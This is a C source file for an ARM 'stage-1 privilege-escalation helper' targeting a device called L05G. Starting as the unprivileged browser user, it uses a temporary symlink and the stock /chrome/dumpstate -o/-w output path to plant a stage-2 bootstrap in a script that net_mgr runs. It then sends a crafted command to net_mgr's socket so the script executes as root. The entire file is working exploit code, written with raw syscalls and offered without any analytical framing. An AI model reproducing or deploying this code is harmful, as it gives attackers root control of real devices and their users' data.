/*
 * Freestanding ARM stage-1 privilege-escalation helper for L05G (own code).
 *
 * Runs initially as the unprivileged browser user (uid 1000). It uses the stock
 * /chrome/dumpstate -o/-w output-write path through a temporary symlink to place
 * the stage-2 bootstrap into a net_mgr-executed script, waits until dumpstate has
 * fully exited (file closed + rename/chown completed, so no writer can overwrite
 * the script afterwards), then asks net_mgr to run that script (as root).
 *
 * Compiled per run into <state-dir>/build/helper.elf (outside any git tree).
 * helper_payload.h is generated per run into the same build directory and defines:
 *   H_LINK_PATH, H_TARGET_PATH, H_DS_BASE, H_DS_TXT, H_STAGE2_PATH (C string literals)
 *   H_MARKER (unsigned char array), H_MARKER_LEN
 *   H_WARG (unsigned char array including trailing NUL byte), H_WARG_LEN
 *
 * No external libc is linked; all calls are direct ARM EABI syscalls.
 */
#include "helper_payload.h"

static inline long sys0(long n) {
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0");
    __asm__ volatile("svc #0" : "=r"(r0) : "r"(r7) : "memory");
    return r0;
}

static inline long sys1(long n, long a0) {
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0") = a0;
    __asm__ volatile("svc #0" : "+r"(r0) : "r"(r7) : "memory");
    return r0;
}

static inline long sys2(long n, long a0, long a1) {
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0") = a0;
    register long r1 __asm__("r1") = a1;
    __asm__ volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r7) : "memory");
    return r0;
}

static inline long sys3(long n, long a0, long a1, long a2) {
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0") = a0;
    register long r1 __asm__("r1") = a1;
    register long r2 __asm__("r2") = a2;
    __asm__ volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r2), "r"(r7) : "memory");
    return r0;
}

static inline long sys4(long n, long a0, long a1, long a2, long a3) {
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0") = a0;
    register long r1 __asm__("r1") = a1;
    register long r2 __asm__("r2") = a2;
    register long r3 __asm__("r3") = a3;
    __asm__ volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r2), "r"(r3), "r"(r7) : "memory");
    return r0;
}

static void sleep_ms_ticks(unsigned int sec, unsigned int nsec) {
    struct {
        unsigned int tv_sec;
        unsigned int tv_nsec;
    } ts;
    ts.tv_sec = sec;
    ts.tv_nsec = nsec;
    sys2(162, (long)&ts, 0);  /* nanosleep */
}

static int has_marker(const unsigned char *buf, long n) {
    long i, k;
    if (n < H_MARKER_LEN) return 0;
    for (i = 0; i <= n - H_MARKER_LEN; i++) {
        int ok = 1;
        for (k = 0; k < H_MARKER_LEN; k++) {
            if (buf[i + k] != H_MARKER[k]) { ok = 0; break; }
        }
        if (ok) return 1;
    }
    return 0;
}

static void poke_net_mgr_once(void) {
    long fd = sys3(281, 1, 5, 0);                    /* socket(AF_UNIX=1, SOCK_SEQPACKET=5, 0) */
    unsigned char addr[40];
    static const unsigned char sun_name[20] = {
        '/','d','e','v','/','s','o','c','k','e','t','/','n','e','t','_','m','g','r',0
    };
    static const unsigned char pkt[20] = {
        'd','n','s',' ','g','o','o','g','l','e','_','s','e','r','v','e','r',' ','1',0
    };
    int k;
    if (fd < 0) return;
    for (k = 0; k < 40; k++) addr[k] = 0;
    addr[0] = 1; addr[1] = 0;
    for (k = 0; k < 20; k++) addr[2 + k] = sun_name[k];
    if (sys3(283, fd, (long)addr, 22) < 0) {         /* connect(fd, addr, 2 + 20) */
        sys1(6, fd);
        return;
    }
    sys3(4, fd, (long)pkt, 20);                      /* write NUL-terminated 20-byte command */
    sleep_ms_ticks(0, 300000000);                    /* hold 0.3s so net_mgr reads before close */
    sys1(6, fd);                                     /* close */
}

static void helper_main(void) {
    long pid;
    long st = 0;
    int i, j, round, it;
    int found = 0;
    int reaped = 0;
    unsigned char buf[2048];

    /* 1) Remove stale symlink, create fresh symlink target -> stock trigger script. */
    sys1(10, (long)H_LINK_PATH);                     /* unlink */
    sys2(83, (long)H_TARGET_PATH, (long)H_LINK_PATH);/* symlink(target, linkpath) */

    /* 2) fork + exec /chrome/dumpstate with -o <base> -w <bootstrap>. */
    pid = sys0(2);                                   /* fork */
    if (pid < 0) sys1(1, 10);

    if (pid == 0) {
        const char *argv[6];
        const char *envp[2];
        argv[0] = "dumpstate";
        argv[1] = "-o";
        argv[2] = H_DS_BASE;
        argv[3] = "-w";
        argv[4] = (const char *)H_WARG;
        argv[5] = (const char *)0;
        envp[0] = "PATH=/sbin:/system/bin:/bin";
        envp[1] = (const char *)0;
        sys3(11, (long)"/chrome/dumpstate", (long)argv, (long)envp); /* execve */
        sys1(1, 127);
    }

    /* 3) Parent: poll until dumpstate wrote our unique marker into the target script. */
    for (i = 0; i < 120; i++) {
        long fd, n, wr;
        sleep_ms_ticks(0, 250000000);                /* 0.25 s */
        wr = sys4(114, pid, (long)&st, 1, 0);        /* wait4(pid, &st, WNOHANG=1, NULL) */
        if (wr == pid) { reaped = 1; }
        fd = sys3(5, (long)H_TARGET_PATH, 0, 0);     /* open O_RDONLY */
        if (fd >= 0) {
            n = sys3(3, fd, (long)buf, 2048);        /* read */
            sys1(6, fd);                             /* close */
            if (n > 0 && has_marker(buf, n)) { found = 1; break; }
        }
        if (reaped) break;                           /* dumpstate exited before writing marker */
    }
    if (!found) sys1(1, 11);                         /* exit 11: marker not found */

    /* 4) Wait until dumpstate child fully exits (closes file, renames .txt.tmp -> .txt, chown). */
    for (j = 0; j < 120 && !reaped; j++) {
        long wr = sys4(114, pid, (long)&st, 1, 0);
        if (wr == pid) { reaped = 1; break; }
        sleep_ms_ticks(0, 250000000);
    }
    if (!reaped) sys1(1, 15);                        /* exit 15: dumpstate did not exit in time */

    /* 5) Remove leftover symlinks only (never follow them); target script keeps w_arg untouched. */
    sys1(10, (long)H_DS_TXT);
    sys1(10, (long)H_LINK_PATH);

    /* 6) Poke net_mgr (with retry) and confirm stage2 ran by observing its script file
     *    appear and then be removed by stage2 itself near the end of stage2. */
    for (round = 0; round < 5; round++) {
        int seen_s2 = 0;
        poke_net_mgr_once();
        for (it = 0; it < 24; it++) {
            long ar;
            sleep_ms_ticks(0, 500000000);            /* 0.5 s */
            ar = sys2(33, (long)H_STAGE2_PATH, 0);   /* access(path, F_OK=0) */
            if (ar == 0) {
                seen_s2 = 1;
            } else if (seen_s2) {
                sys1(1, 0);                          /* exit 0: stage2 completed and cleaned up */
            }
        }
    }
    sys1(1, 16);                                     /* exit 16: net_mgr pokes exhausted */
}

void _start(void) {
    helper_main();
    sys1(1, 1);
    for (;;) { }
}
